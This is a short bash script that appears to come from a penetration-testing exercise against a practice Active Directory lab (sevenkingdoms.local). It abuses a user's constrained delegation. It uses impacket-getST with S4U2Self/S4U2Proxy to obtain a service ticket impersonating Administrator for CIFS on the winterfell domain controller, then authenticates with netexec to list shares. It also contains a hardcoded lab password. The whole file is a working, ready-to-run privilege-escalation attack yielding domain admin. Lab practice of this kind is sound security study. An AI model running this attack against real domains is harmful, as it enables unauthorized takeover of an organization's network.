#!/usr/bin/env bash
# Abuse jon.snow's constrained delegation (with TRUSTED_TO_AUTH_FOR_DELEGATION):
#  1) S4U2Self+S4U2Proxy to forge a TGS as Administrator → CIFS/winterfell
#  2) Authenticate to winterfell (north DC) with that ticket
# This effectively gives Domain Admin on the north child domain.

set -u

DC=192.168.56.11
DCHOST=winterfell.north.sevenkingdoms.local
JON_CRED='north.sevenkingdoms.local/jon.snow:iknownothing'
TARGET_SPN="CIFS/${DCHOST}"
IMPERSONATE=Administrator

echo "[*] Step 1: S4U2Self + S4U2Proxy -- forge TGS as $IMPERSONATE for $TARGET_SPN"
cd /tmp && rm -f "${IMPERSONATE}@CIFS_*"
impacket-getST -spn "${TARGET_SPN}" -impersonate "${IMPERSONATE}" "${JON_CRED}" -dc-ip "${DC}"

CCACHE="/tmp/${IMPERSONATE}@CIFS_${DCHOST}@NORTH.SEVENKINGDOMS.LOCAL.ccache"
echo
echo "[*] Step 2: Forged TGS saved to:"
ls -la "${CCACHE}"

echo
echo "[*] Step 3: Use the ticket to access ${DCHOST} as ${IMPERSONATE}"
export KRB5CCNAME="${CCACHE}"
nxc smb "${DCHOST}" --use-kcache --shares 2>&1 | head -20
